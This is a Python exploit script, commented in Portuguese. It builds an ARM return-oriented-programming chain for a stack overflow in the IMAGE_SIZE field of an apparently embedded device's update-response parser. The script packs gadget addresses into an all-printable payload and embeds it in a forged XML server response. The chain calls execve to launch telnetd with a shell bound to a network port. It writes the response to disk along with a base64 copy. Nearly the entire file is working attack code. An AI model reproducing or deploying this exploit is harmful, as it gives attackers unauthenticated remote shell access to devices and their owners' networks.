#!/usr/bin/env python3
"""Resposta BE que explora o overflow de IMAGE_SIZE no parser B.

IMAGE_SIZE -> r7+0x14; saved LR em r7+0x3c (offset 40); cadeia em r7+0x40.
Payload = 40 x 'A' + G_POP5 + cadeia (182 palavras, todas ASCII imprimivel).
Cadeia validada no Unicorn: execve('/bin/sh', argv, envp) -> telnetd -p 23.
"""
import base64, html, os, struct
G_POP5=0x40215448
G_STORE=0x40224764
G_POP_R1=0x402f3f54
G_BLX_R3=0x402e4c7c
G_MOV_R3_11=0x402e3324
G_POP_FP=0x40215c7c
G_MOV_R0_11=0x402a7628
G_R0=0x40224948
G_R1=0x402e4b34
G_R2=0x4028454c
G_SVC=0x40215b5c
G_MOV_R0_0=0x40294460
G_ZERO_STORE=0x402d5858
BINSH=0x40307074
filler=0x40322020
writes=[
 (0x40322020,BINSH),(0x40322024,0x40307070),(0x40322028,0x40322040),
 (0x40322040,0x6e6c6574),(0x40322044,0x20647465),(0x40322048,0x2f206c2d),
 (0x4032204c,0x2f6e6962),(0x40322050,0x2d206873),(0x40322054,0x33322070),
 (0x40322058,0x2d203332),(0x4032205c,0x72203b46),(0x40322060,0x6f6f6265),(0x40322064,0x662d2074),
 (0x40322124,0x40322020),(0x40322140,G_R0),(0x40322148,BINSH),(0x40322150,G_SVC),
]
chain=[]
chain += [filler,filler,writes[0][0],writes[0][1],filler,G_STORE]
for i in range(1,len(writes)):
    chain += [filler,filler,writes[i][0],writes[i][1],filler,G_STORE]
chain += [G_MOV_R3_11,filler,filler,filler,filler,G_POP_R1]
chain += [0x4032212c,G_BLX_R3]
chain += [G_POP5,G_POP5]
chain += [0x40322160,0x40322160,0x40322160,filler,filler,G_R2]
X=[filler]*56
X[16//4]=0x40322068
X[128//4]=0x40322160
X[132//4]=G_R1
X[188//4]=0x40322020
X[180//4]=G_POP_FP
X[212//4]=0x40322140
X[216//4]=G_MOV_R0_11
chain += X
chain_bytes=b''.join(struct.pack('<I',w) for w in chain)
payload=b'A'*40+struct.pack('<I',G_POP5)+chain_bytes
print('payload bytes',len(payload),'chain words',len(chain))
# verify saved LR offset and chain offset
assert payload[40:44]==struct.pack('<I',G_POP5)
assert all(0x20<=b<=0x7e for b in payload)

REQ_ID='00000000031542094285'
IMG_DIR='x'; IMG_NAME='x'; IMG_URL='http://x/'
CDN_URL='http://192.0.2.10:18081/'
name_esc=html.escape(payload.decode('latin1'),quote=True)
xml=('<?xml version="1.0" encoding="utf-8"?>'
     '<RESPONSE>'
     f'<REQ_ID>{REQ_ID}</REQ_ID>'
     '<RESULT_CD>900</RESULT_CD><MSG>u</MSG>'
     f'<IMAGE_URL>{IMG_URL}</IMAGE_URL>'
     '<UPDATE_CNT>1</UPDATE_CNT>'
     f'<IMAGE_SIZE>{name_esc}</IMAGE_SIZE>'
     f'<IMAGE_DIR>{IMG_DIR}</IMAGE_DIR><IMAGE_NAME>{IMG_NAME}</IMAGE_NAME>'
     '<IMAGE_REV>1</IMAGE_REV><IMAGE_VER>1</IMAGE_VER>'
     f'<CDN_URL>{CDN_URL}</CDN_URL>'
     '</RESPONSE>').encode('utf-8')
out=os.path.join(os.path.dirname(os.path.abspath(__file__)),'rop_stack_response.xml')
open(out,'wb').write(xml); open(out+'.b64','wb').write(base64.b64encode(xml))
print('response raw',len(xml),'b64',len(base64.b64encode(xml)),'wrote',out)
